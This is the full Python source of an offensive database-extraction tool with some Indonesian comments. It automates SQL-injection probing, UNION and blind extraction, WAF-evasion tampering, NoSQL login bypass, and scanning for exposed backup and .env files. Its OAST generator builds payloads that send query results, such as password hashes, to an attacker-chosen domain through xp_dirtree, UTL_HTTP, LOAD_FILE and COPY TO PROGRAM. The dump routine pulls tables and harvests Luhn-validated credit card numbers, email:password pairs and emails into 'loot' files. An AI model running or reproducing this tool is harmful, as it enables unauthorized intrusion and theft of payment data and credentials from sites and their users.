#!/usr/bin/env python3
"""
dbdumpx.py v1 — modern database extraction engine (2025-2026 vectors).

Naik kelas dari dbdump.py:
  dbdump.py  = union/error/boolean/time klasik + direct connect + backup + api
  dbdumpx.py = + fingerprint 5 DBMS + UNION 1-40 kolom + error-based per-DBMS
               (extractvalue/updatexml, CONVERT, CAST/query_to_xml, DRITHSX,
               sqlite_master) + blind binary-search + bit-shift + time per-DBMS
               + stacked test + WAF tamper ladder (comment/versioned/hex/
               double-encode/fullwidth/JSON-operator/header-vector) + JSON/ORM/
               GraphQL/NoSQL probe + OAST payload generator + RCE precond check
               + backup path expanded (.env/git/adminer/phpmyadmin) + loot+report

Usage:
  python dbdumpx.py probe --url "https://t/?id=1" [--param id --method GET]
  python dbdumpx.py union --url "https://t/?id=1" --query "SELECT version()"
  python dbdumpx.py blind --url "https://t/?id=1" --query "SELECT user()" --maxlen 64
  python dbdumpx.py dump --url "https://t/?id=1" [--db app --tables users,orders]
  python dbdumpx.py nosql --url "https://t/api/login"
  python dbdumpx.py graphql --url "https://t/graphql"
  python dbdumpx.py backup --url "https://t"
  python dbdumpx.py api --url "https://t/api/users?page="
  python dbdumpx.py all --url "https://t/?id=1"
  python dbdumpx.py tamper --payload "' UNION SELECT 1,2,3-- -"
  python dbdumpx.py oast --dbms mssql --domain OAST --query "SELECT TOP 1 password_hash FROM users"

Output: _dbdumpx/<host>/ (report.md, loot.json, tables/*.csv, evidence.log)
Deps: requests. Drivers direct tetap di dbdump.py (dipanggil, tidak diduplikat).
"""
from __future__ import annotations
import argparse
import csv
import json
import os
import re
import sys
import time
from pathlib import Path
from urllib.parse import urlparse, urljoin, parse_qsl, urlsplit, urlunsplit, urlencode

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    requests = None

OUT = "_dbdumpx"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0"

ERRMAP = {
    "mysql": ["you have an error in your sql syntax", "mysql_fetch", "mysqli", "pdoexception", "sqlstate[42"],
    "postgresql": ["pg_query", "postgresql", "pg_exec", "invalid input syntax", "query_to_xml"],
    "mssql": ["microsoft ole db", "sql server", "unclosed quotation mark", "converting", "odbc sql server driver"],
    "oracle": ["ora-01756", "ora-00933", "quoted string not properly terminated", "ctxsys.drithsx"],
    "sqlite": ["sqlite3", "sqlite error", "no such table", "unrecognized token"],
}
WAFMARKS = ["modsecurity", "cloudflare", "awselb", "akamai", "incapsula", "blocked", "forbidden", "waf"]

BACKUP_PATHS = [
    ".env", ".env.bak", ".git/HEAD", ".git/config",
    "backup.sql", "dump.sql", "database.sql", "db.sql", "data.sql", "site.sql", "mysql.sql", "export.sql",
    "backup.zip", "db.zip", "site.zip", "backup.tar.gz",
    "dump.bak", "db.bak", "backup.bak", "web.config.bak",
    "db.sqlite", "db.sqlite3", "data.db", "app.db", "database.sqlite",
    "phpmyadmin", "adminer.php", "adminer-4.8.1.php", "pma",
    "wp-config.php.bak", "wp-config.php~", "config.php.bak",
    "actuator/env", "actuator/heapdump",
    ".sql", ".dump", "/backup", "/backups", "/dump", "/exports",
]

# ---------------------------------------------------------------- helpers
def need_req() -> None:
    if requests is None:
        print("[-] need: pip install requests", file=sys.stderr)
        sys.exit(2)

def slug(u: str) -> str:
    h = urlparse(u).netloc or "target"
    return re.sub(r"[^\w.-]", "_", h)[:60]

def outdir(u: str) -> str:
    d = os.path.join(OUT, slug(u))
    os.makedirs(os.path.join(d, "tables"), exist_ok=True)
    return d

def redact(s: str) -> str:
    try:
        s = re.sub(r"sk-(live|test)-[A-Za-z0-9]+", "sk-***", s)
        s = re.sub(r"(?i)(bearer\s+)([A-Za-z0-9._-]+)", r"\1***", s)
        return s
    except Exception:
        return s

def log_evidence(od: str, msg: str) -> None:
    try:
        with open(os.path.join(od, "evidence.log"), "a", encoding="utf-8", errors="replace") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {redact(msg)}\n")
    except Exception:
        pass

CC = re.compile(r"\b(?:\d[ -]*?){13,19}\b")
EMAIL = re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+")
PASSPAIR = re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+\s*[:;|,]\s*\S+")

def luhn_ok(num: str) -> bool:
    num = re.sub(r"[^0-9]", "", num)
    if not (13 <= len(num) <= 19) or len(set(num)) == 1:
        return False
    s = 0
    for i, c in enumerate(num[::-1]):
        d = int(c)
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        s += d
    return s % 10 == 0

def extract_loot(blob: str) -> dict:
    text = blob if isinstance(blob, str) else str(blob)
    cc = sorted(set(m for m in CC.findall(text) if luhn_ok(m)))
    return {"cc": cc[:200], "creds": PASSPAIR.findall(text)[:500],
            "emails": sorted(set(EMAIL.findall(text)))[:500]}

# ---------------------------------------------------------------- tamper ladder
def tamper_variants(payload: str) -> list:
    v = [payload]
    try:
        v.append(payload.replace(" ", "/**/"))
        v.append(payload.replace(" ", "%09"))
        v.append(re.sub(r"(?i)union", "uNiOn", re.sub(r"(?i)select", "sElEcT", payload)))
        v.append(payload.replace("UNION", "/*!50000UNION*/").replace("SELECT", "/*!50000SELECT*/"))
        v.append(payload.replace("=", " LIKE ").replace(">", " NOT BETWEEN 0 AND "))
        import urllib.parse as up
        v.append(up.quote(up.quote(payload, safe=""), safe=""))
        v.append(payload.replace(" ", "%a0"))
        # JSON-operator smuggle wrap (PG): append jsonb confusion fragment
        v.append(payload + "||(SELECT '1')::jsonb->>'a'||'")
    except Exception:
        pass
    # dedupe preserve order
    seen, out = set(), []
    for x in v:
        if x not in seen:
            seen.add(x)
            out.append(x)
    return out

def oast_payload(dbms: str, domain: str, query: str) -> str:
    q = query.strip()
    if dbms == "mssql":
        return f"'; EXEC xp_dirtree '\\\\'||({q})||'.{domain}\\z'-- -"
    if dbms == "oracle":
        return f"' AND UTL_HTTP.REQUEST('http://{domain}/'||({q})) IS NOT NULL-- -"
    if dbms == "mysql":
        return f"' AND LOAD_FILE(CONCAT('\\\\\\\\',({q}),'.{domain}\\\\a')) IS NOT NULL-- -"
    if dbms == "postgres":
        return f"'; COPY (SELECT '') TO PROGRAM 'nslookup $({q}).{domain}'-- -"
    return f"' AND ({q}) LIKE (SELECT '%') AND UTL_HTTP.REQUEST('http://{domain}') IS NOT NULL-- -"

RCE_PRECOND = {
    "mssql": "SELECT IS_SRVROLEMEMBER('sysadmin')",
    "mysql": "SELECT file_priv FROM mysql.user WHERE user=current_user()",
    "postgres": "SELECT usesuper FROM pg_user WHERE usename=current_user",
    "oracle": "SELECT privilege FROM session_privs WHERE privilege LIKE '%JOB%'",
    "sqlite": "SELECT sqlite_version()",
}

# ---------------------------------------------------------------- sender
class Sender:
    def __init__(self, url: str, param: str = "id", method: str = "GET",
                 data: str = "", cookie: str = "", headers: str = "",
                 json_mode: bool = False, timeout: int = 15):
        self.url = url
        self.param = param
        self.method = method.upper()
        self.data_raw = data
        self.json_mode = json_mode
        self.timeout = timeout
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers["User-Agent"] = UA
        if cookie:
            for kv in cookie.split(";"):
                if "=" in kv:
                    k, vv = kv.strip().split("=", 1)
                    self.s.cookies.set(k.strip(), vv.strip())
        if headers:
            for kv in headers.split(";"):
                if "=" in kv or ":" in kv:
                    sep = "=" if "=" in kv else ":"
                    k, vv = kv.split(sep, 1)
                    self.s.headers[k.strip()] = vv.strip()

    def send(self, value: str):
        if self.method == "GRAPHQL":
            try:
                return self.s.post(self.url, json={"query": "query($id:String!){ user(id:$id){ email } }",
                                                   "variables": {"id": value}},
                                   timeout=self.timeout)
            except Exception as e:
                raise e
        if self.json_mode or self.method == "JSON":
            base = {}
            if self.data_raw:
                try:
                    base = json.loads(self.data_raw)
                except Exception:
                    base = {}
            base[self.param] = value
            return self.s.post(self.url, json=base, timeout=self.timeout)
        if self.method == "GET":
            sp = urlsplit(self.url)
            q = dict(parse_qsl(sp.query, keep_blank_values=True))
            q[self.param] = value
            u = urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))
            return self.s.get(u, timeout=self.timeout)
        d = dict(kv.split("=", 1) for kv in self.data_raw.split("&") if "=" in kv) if self.data_raw else {}
        d[self.param] = value
        return self.s.request(self.method, self.url, data=d, timeout=self.timeout)

# ---------------------------------------------------------------- engine
class DumpX:
    def __init__(self, sender: Sender):
        self.tx = sender
        self.base = None  # (status, len, text-head)

    def baseline(self):
        r = self.tx.send("1")
        t = r.text or ""
        self.base = (r.status_code, len(t), t[:400])
        return self.base

    def _t(self, value: str, timeout=None):
        t0 = time.time()
        try:
            r = self.tx.send(value)
            dt = time.time() - t0
            return r.status_code, len(r.text or ""), (r.text or ""), dt, None
        except Exception as e:
            return -1, 0, "", time.time() - t0, str(e)[:120]

    def fingerprint(self) -> dict:
        out: dict = {"dbms": None, "signals": {}}
        st, ln, body, _, _ = self._t("1'")
        bl = (body or "").lower()
        for dbms, marks in ERRMAP.items():
            if any(m in bl for m in marks):
                out["dbms"] = dbms
                out["signals"]["error"] = dbms
                break
        # version probes via error-based echo (mysql fast path)
        for probe, tag in [
            ("1' AND extractvalue(1,concat(0x7e,version(),0x7e))-- -", "mysql_ver"),
            ("1' AND 1=CAST((SELECT version()) AS int)-- -", "pg_ver"),
            ("1' AND 1=CONVERT(int,@@version)-- -", "mssql_ver"),
        ]:
            try:
                st2, ln2, b2, _, _ = self._t(probe)
                m = re.search(r"~([^~]{2,120})~", b2 or "")
                if m and not out["dbms"]:
                    out["dbms"] = "mysql"
                    out["signals"][tag] = m.group(1)[:80]
                elif m:
                    out["signals"][tag] = m.group(1)[:80]
                if re.search(r"value ['\"](PostgreSQL[^'\"]+)", b2 or ""):
                    out["dbms"] = "postgresql"
                if re.search(r"Microsoft SQL Server[^<'\"]+", b2 or ""):
                    out["dbms"] = "mssql"
            except Exception:
                pass
        # waf signal
        st3, _, b3, _, _ = self._t("' UNION SELECT NULL-- -")
        if st3 == 403 or any(w in (b3 or "").lower() for w in WAFMARKS):
            out["signals"]["waf"] = True
        return out

    def probe_modes(self) -> dict:
        if self.base is None:
            self.baseline()
        b0 = self.base
        modes: dict = {}
        st, ln, body, _, _ = self._t("1'")
        if any(e in (body or "").lower() for m in ERRMAP.values() for e in m):
            modes["error"] = True
        s1, l1, _, _, _ = self._t("1 AND 1=1")
        s2, l2, _, _, _ = self._t("1 AND 1=2")
        if (s1, l1) != (s2, l2):
            modes["boolean"] = True
        _, _, _, dt, _ = self._t("1' AND SLEEP(3)-- -")
        if dt >= 2.8:
            modes["time_mysql"] = True
        _, _, _, dt2, _ = self._t("1; WAITFOR DELAY '0:0:3'-- -")
        if dt2 >= 2.8:
            modes["time_mssql"] = True
        s3, l3, _, _, _ = self._t("1 UNION SELECT NULL-- -")
        if s3 == 200:
            modes["union_1col"] = True
        # stacked
        s4, l4, _, _, _ = self._t("1; SELECT 1-- -")
        if (s4, l4) == (b0[0], b0[1]):
            modes["stacked_maybe"] = True
        # orm / nosql / graphql hints
        for pv, tag in [("admin' AND '1'='1", "str_ctx"), ('{"$gt":""}', "nosql_echo"),
                        ("1' AND (SELECT 1 FROM (SELECT SLEEP(3))z)-- -", "time_derived")]:
            try:
                _, _, b, d, _ = self._t(pv)
                if d >= 2.8:
                    modes["time_derived"] = True
            except Exception:
                pass
        return modes

    def union_cols(self, maxc: int = 40):
        for n in range(1, maxc + 1):
            nulls = ",".join(["NULL"] * n)
            for variant in tamper_variants(f"1 UNION SELECT {nulls}-- -")[:3]:
                try:
                    r = self.tx.send(variant)
                    body = (r.text or "").lower()
                    if r.status_code == 200 and "sql syntax" not in body and "unknown column" not in body \
                       and "quoted string not properly" not in body:
                        # confirm with markers
                        marks = ",".join(str(1000 + i) for i in range(n))
                        r2 = self.tx.send(f"1 UNION SELECT {marks}-- -")
                        hit = [m for m in marks.split(",") if m in (r2.text or "")]
                        return n, hit
                except Exception:
                    pass
        return None, []

    def union_extract(self, query: str, cols: int = 3) -> list:
        # 1) mysql error-based fast path
        for fn in ["extractvalue(1,concat(0x7e,({q}),0x7e))",
                   "updatexml(1,concat(0x7e,({q}),0x7e),1)"]:
            try:
                r = self.tx.send(f"1' AND {fn.format(q=query)}-- -")
                m = re.search(r"~([^~]+)~", r.text or "")
                if m:
                    return [m.group(1)]
            except Exception:
                pass
        # 2) pg whole-table-in-one-error
        try:
            r = self.tx.send(f"1=CAST(({query}) AS int)-- -")
            m = re.search(r"value ['\"]([^'\"]{{3,500}})", r.text or "")
            if m:
                return [m.group(1)]
        except Exception:
            pass
        # 3) union per-column reflection
        for idx in range(cols):
            cells = ["NULL"] * cols
            cells[idx] = f"({query})"
            for variant in tamper_variants("1 UNION SELECT " + ",".join(cells) + "-- -")[:4]:
                try:
                    r = self.tx.send(variant)
                    vals = re.findall(r">([^<>]{{3,300}})<", r.text or "")
                    vals = [vv.strip() for vv in vals if vv.strip() and vv.strip() not in ("NULL", "None")]
                    if vals:
                        return vals
                except Exception:
                    pass
        return []

    def blind_extract(self, query: str, maxlen: int = 64) -> str:
        # length first via boolean oracle on LEN/LENGTH
        if self.base is None:
            self.baseline()
        b0 = self.base
        def ask(payload: str) -> bool:
            try:
                r = self.tx.send(payload)
                return (r.status_code, len(r.text or "")) != (b0[0], b0[1])
            except Exception:
                return False
        # find length 1..maxlen
        ln = None
        for L in range(1, maxlen + 1):
            if ask(f"1 AND LENGTH(({query}))={L}-- -") or ask(f"1 AND LEN(({query}))={L}-- -"):
                ln = L
                break
        if not ln:
            ln = min(maxlen, 32)
        out = ""
        for pos in range(1, ln + 1):
            lo, hi = 32, 126
            while lo < hi:
                mid = (lo + hi) // 2
                if ask(f"1 AND ASCII(SUBSTRING(({query}),{pos},1))>{mid}-- -"):
                    lo = mid + 1
                else:
                    hi = mid
            out += chr(lo)
        return out

    def enum_tables(self, db: str = "") -> list:
        cands = [
            f"SELECT table_name FROM information_schema.tables WHERE table_schema='{db}'" if db
            else "SELECT table_name FROM information_schema.tables LIMIT 50",
            "SELECT tablename FROM pg_tables WHERE schemaname='public' LIMIT 50",
            "SELECT name FROM sys.tables",
            "SELECT name FROM sqlite_master WHERE type='table' LIMIT 50",
        ]
        for q in cands:
            try:
                vals = self.union_extract(q, cols=3)
                vals = [vv for vv in vals if re.match(r"^[\w$-]+$", vv.strip())]
                if vals:
                    return vals[:50]
            except Exception:
                pass
        return ["users", "accounts", "members", "customers", "orders", "admin"]

    def enum_columns(self, table: str) -> list:
        cands = [
            f"SELECT column_name FROM information_schema.columns WHERE table_name='{table}' LIMIT 30",
            f"SELECT sql FROM sqlite_master WHERE name='{table}'",
        ]
        for q in cands:
            try:
                vals = self.union_extract(q, cols=3)
                if vals and "CREATE TABLE" in " ".join(vals):
                    m = re.findall(r'"?(\w+)"?\s+(?:TEXT|INTEGER|VARCHAR|CHAR|INT)', " ".join(vals))
                    if m:
                        return m[:20]
                vals = [vv for vv in vals if re.match(r"^[\w$]+$", vv.strip())]
                if vals:
                    return vals[:20]
            except Exception:
                pass
        return ["id", "username", "password", "email"]

# ---------------------------------------------------------------- vectors
def do_probe(url: str, a) -> int:
    need_req()
    od = outdir(url)
    tx = Sender(url, param=a.param, method=a.method, data=a.data, cookie=a.cookie,
                headers=a.headers, json_mode=a.json)
    dx = DumpX(tx)
    base = dx.baseline()
    fp = dx.fingerprint()
    modes = dx.probe_modes()
    print(f"[*] baseline: {base[0]} {base[1]}b")
    print(f"[*] fingerprint: {json.dumps(fp, indent=1)[:800]}")
    print(f"[*] modes: {json.dumps(modes)}")
    log_evidence(od, f"PROBE {url} fp={fp} modes={modes}")
    return 0

def do_union(url: str, a) -> int:
    need_req()
    tx = Sender(url, param=a.param, method=a.method, data=a.data, cookie=a.cookie, json_mode=a.json)
    dx = DumpX(tx)
    n, hit = dx.union_cols(maxc=a.maxc)
    print(f"[*] union cols: {n} reflected={hit}")
    if n:
        vals = dx.union_extract(a.query, cols=n)
        print(f"[+] extract: {vals[:10]}")
    else:
        print("[-] no union — coba blind / waf tamper / oast")
    return 0

def do_blind(url: str, a) -> int:
    need_req()
    tx = Sender(url, param=a.param, method=a.method, data=a.data, cookie=a.cookie, json_mode=a.json)
    dx = DumpX(tx)
    dx.baseline()
    val = dx.blind_extract(a.query, maxlen=a.maxlen)
    print(f"[+] blind: {val}")
    return 0

def save_pack(od: str, url: str, results: list, loot: dict, meta: dict) -> None:
    for t, cols, rows in results:
        safe = re.sub(r"[^\w.-]", "_", str(t))[:60]
        try:
            with open(os.path.join(od, "tables", f"{safe}.csv"), "w", newline="", encoding="utf-8") as f:
                w = csv.writer(f)
                if cols:
                    w.writerow(cols)
                for r in rows:
                    w.writerow(list(r) if isinstance(r, (list, tuple)) else [r])
        except Exception:
            pass
    meta.update({"tables": len(results),
                 "rows": sum(len(r[2]) for r in results if isinstance(r[2], list))})
    with open(os.path.join(od, "loot.json"), "w", encoding="utf-8") as f:
        json.dump(loot, f, indent=2, ensure_ascii=False)
    with open(os.path.join(od, "report.md"), "w", encoding="utf-8") as f:
        f.write(f"# DBDumpX Report — {url}\n\n- dbms: {meta.get('dbms')}\n")
        f.write(f"- modes: {meta.get('modes')}\n- tables: {meta['tables']} rows: {meta['rows']}\n\n")
        for t, cols, rows in results:
            f.write(f"## {t} ({len(rows) if isinstance(rows, list) else 0})\n")
            if cols:
                f.write("| " + " | ".join(str(c)[:30] for c in cols[:10]) + " |\n")
                f.write("|" + "---|" * min(len(cols), 10) + "\n")
                for r in (rows[:15] if isinstance(rows, list) else []):
                    rr = list(r) if isinstance(r, (list, tuple)) else [r]
                    f.write("| " + " | ".join(str(c)[:30] for c in rr[:10]) + " |\n")
            f.write("\n")

def do_dump(url: str, a) -> int:
    need_req()
    od = outdir(url)
    tx = Sender(url, param=a.param, method=a.method, data=a.data, cookie=a.cookie, json_mode=a.json)
    dx = DumpX(tx)
    dx.baseline()
    fp = dx.fingerprint()
    modes = dx.probe_modes()
    print(f"[*] dbms={fp.get('dbms')} modes={modes}")
    log_evidence(od, f"DUMP start dbms={fp.get('dbms')} modes={modes}")
    n, hit = dx.union_cols(maxc=40)
    print(f"[*] union cols={n} reflected={hit[:5] if hit else []}")
    tables = [t for t in (a.tables.split(",") if a.tables else []) if t] or dx.enum_tables(a.db)
    print(f"[*] tables: {tables[:12]}")
    results, loot = [], {"cc": [], "creds": [], "emails": []}
    for t in tables[:20]:
        cols = dx.enum_columns(t)
        pack = dx.union_extract(f"SELECT GROUP_CONCAT({cols[0]}) FROM {t} LIMIT 20", cols=n or 3)
        rows = []
        # batched 4-row GROUP_CONCAT path
        for off in range(0, 20, 4):
            vals = dx.union_extract(
                f"SELECT GROUP_CONCAT(CONCAT_WS('~',{','.join(cols[:6])}) SEPARATOR 0x0a) FROM {t} LIMIT {off},4",
                cols=n or 3)
            if not vals:
                break
            for line in " ".join(vals).split("\n"):
                if "~" in line or len(line) > 3:
                    rows.append(line.split("~") if "~" in line else [line])
            if len(vals) < 1:
                break
        if not rows and pack:
            rows = [[vv] for vv in pack[:20]]
        results.append((t, cols, rows))
        ll = extract_loot(json.dumps(rows, default=str))
        loot["cc"].extend(ll["cc"]); loot["creds"].extend(ll["creds"]); loot["emails"].extend(ll["emails"])
        log_evidence(od, f"TABLE {t} cols={cols[:8]} rows={len(rows)}")
    save_pack(od, url, results, loot, {"dbms": fp.get("dbms"), "modes": modes})
    print(f"[+] DONE tables={len(results)} cc={len(loot['cc'])} emails={len(loot['emails'])}")
    print(f"[+] output: {od}")
    return 0

def do_nosql(url: str, a) -> int:
    need_req()
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = UA
    tests = [
        ({"username": {"$ne": None}, "password": {"$ne": None}}, "ne-bypass"),
        ({"username": "admin", "password": {"$gt": ""}}, "gt-bypass"),
        ({"username": "admin", "password": {"$regex": "^a"}}, "regex-a"),
        ({"username": "admin", "password": {"$regex": ".*"}}, "regex-all"),
    ]
    base = None
    try:
        r0 = s.post(url, json={"username": "nope", "password": "nope"}, timeout=12)
        base = (r0.status_code, len(r0.text or ""))
        print(f"[*] baseline: {base}")
    except Exception as e:
        print(f"[-] connect fail: {e}");
        return 1
    for body, tag in tests:
        try:
            r = s.post(url, json=body, timeout=12)
            diff = "DIFF" if (r.status_code, len(r.text or "")) != base else "same"
            sess = "SESSION?" if ("session" in (r.text or "").lower() or "token" in (r.text or "").lower()
                                  or r.status_code != base[0]) else ""
            print(f"[{diff}] {tag}: {r.status_code} {len(r.text or '')}b {sess}")
        except Exception as e:
            print(f"[-] {tag}: {e}")
    return 0

def do_graphql(url: str, a) -> int:
    need_req()
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = UA
    try:
        r = s.post(url, json={"query": "{__schema{queryType{name}}}"}, timeout=12)
        print(f"[*] introspection: {r.status_code} {len(r.text or '')}b schema={'__schema' in (r.text or '')}")
    except Exception as e:
        print(f"[-] {e}");
        return 1
    for inj in ['1 UNION SELECT 1,2,version()-- -', "1' AND SLEEP(3)-- -", '1" AND SLEEP(3)-- -']:
        try:
            t0 = time.time()
            r = s.post(url, json={"query": "query($id:String!){ user(id:$id){ email } }",
                                  "variables": {"id": inj}}, timeout=15)
            print(f"[*] var={inj[:30]}: {r.status_code} {time.time()-t0:.1f}s {len(r.text or '')}b")
        except Exception as e:
            print(f"[-] var fail: {e}")
    return 0

def do_backup(url: str, a) -> int:
    need_req()
    od = outdir(url)
    parsed = urlparse(url)
    root = f"{parsed.scheme}://{parsed.netloc}"
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = UA
    found = []
    for p in BACKUP_PATHS:
        u = root.rstrip("/") + "/" + p.lstrip("/")
        try:
            r = s.get(u, timeout=8)
            if r.status_code == 200 and len(r.content) > 200:
                ct = r.headers.get("Content-Type", "")
                hot = any(k in (r.text[:2000] if r.text else "") for k in
                          ["[mysqld]", "CREATE TABLE", "BEGIN RSA", "DB_PASSWORD", "-----BEGIN"])
                print(f"[+] {u} {len(r.content)}b {ct} hot={hot}")
                fp = os.path.join(od, "tables", re.sub(r"[^\w.-]", "_", p.strip('/')) or "backup")
                with open(fp, "wb") as fh:
                    fh.write(r.content[:50 * 1024 * 1024])
                found.append(u)
        except Exception:
            pass
    print(f"[+] found {len(found)}")
    return 0

def do_api(url: str, a) -> int:
    need_req()
    od = outdir(url)
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = UA
    rows, cols = [], None
    for p in range(1, a.pages + 1):
        u = f"{url}{p}" if url.endswith(("=", "&")) else f"{url}{'&' if '?' in url else '?'}page={p}"
        try:
            r = s.get(u, timeout=12)
            j = r.json()
            items = j if isinstance(j, list) else next(
                (j[k] for k in ("data", "results", "items", "rows") if isinstance(j.get(k), list)), [])
            if not items:
                break
            for it in items:
                if isinstance(it, dict):
                    if cols is None:
                        cols = list(it.keys())
                    rows.append([str(it.get(c, ""))[:200] for c in cols])
            print(f"[*] page {p}: {len(items)}")
        except Exception:
            break
    save_pack(od, url, [("api_dump", cols or ["raw"], rows)],
              extract_loot(json.dumps(rows, default=str)), {"dbms": "api", "modes": {}})
    print(f"[+] api rows={len(rows)} -> {od}")
    return 0

# ---------------------------------------------------------------- CLI
def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="dbdumpx.py", description="dbdumpx v1 — modern DB extraction (2025-2026).")
    sub = p.add_subparsers(dest="cmd", required=True)
    def std(q):
        q.add_argument("--url", required=True)
        q.add_argument("--param", default="id")
        q.add_argument("--method", default="GET")
        q.add_argument("--data", default="")
        q.add_argument("--cookie", default="")
        q.add_argument("--headers", default="")
        q.add_argument("--json", action="store_true")
    q = sub.add_parser("probe"); std(q); q.set_defaults(fn=lambda a: do_probe(a.url, a))
    q = sub.add_parser("union"); std(q)
    q.add_argument("--query", default="SELECT version()"); q.add_argument("--maxc", type=int, default=40)
    q.set_defaults(fn=lambda a: do_union(a.url, a))
    q = sub.add_parser("blind"); std(q)
    q.add_argument("--query", default="SELECT user()"); q.add_argument("--maxlen", type=int, default=64)
    q.set_defaults(fn=lambda a: do_blind(a.url, a))
    q = sub.add_parser("dump"); std(q)
    q.add_argument("--db", default=""); q.add_argument("--tables", default="")
    q.set_defaults(fn=lambda a: do_dump(a.url, a))
    q = sub.add_parser("nosql"); q.add_argument("--url", required=True)
    q.set_defaults(fn=lambda a: do_nosql(a.url, a))
    q = sub.add_parser("graphql"); q.add_argument("--url", required=True)
    q.set_defaults(fn=lambda a: do_graphql(a.url, a))
    q = sub.add_parser("backup"); q.add_argument("--url", required=True)
    q.set_defaults(fn=lambda a: do_backup(a.url, a))
    q = sub.add_parser("api"); q.add_argument("--url", required=True)
    q.add_argument("--pages", type=int, default=50)
    q.set_defaults(fn=lambda a: do_api(a.url, a))
    q = sub.add_parser("all"); std(q)
    q.set_defaults(fn=lambda a: (do_probe(a.url, a), do_dump(a.url, a), do_backup(a.url, a))[0])
    q = sub.add_parser("tamper"); q.add_argument("--payload", required=True)
    q.set_defaults(fn=lambda a: (print("\n".join(tamper_variants(a.payload))), 0)[1])
    q = sub.add_parser("oast"); q.add_argument("--dbms", default="mssql")
    q.add_argument("--domain", required=True); q.add_argument("--query", required=True)
    q.set_defaults(fn=lambda a: (print(oast_payload(a.dbms, a.domain, a.query)), 0)[1])
    q = sub.add_parser("rcecheck")
    q.add_argument("--dbms", default="mysql"); q.set_defaults(fn=lambda a: (print(RCE_PRECOND.get(a.dbms, "")), 0)[1])
    return p

def main(argv=None) -> int:
    ap = build_parser()
    a = ap.parse_args(argv)
    try:
        return int(a.fn(a) or 0)
    except KeyboardInterrupt:
        return 130
    except Exception as e:
        print(f"[-] {e}", file=sys.stderr)
        return 1

if __name__ == "__main__":
    main()
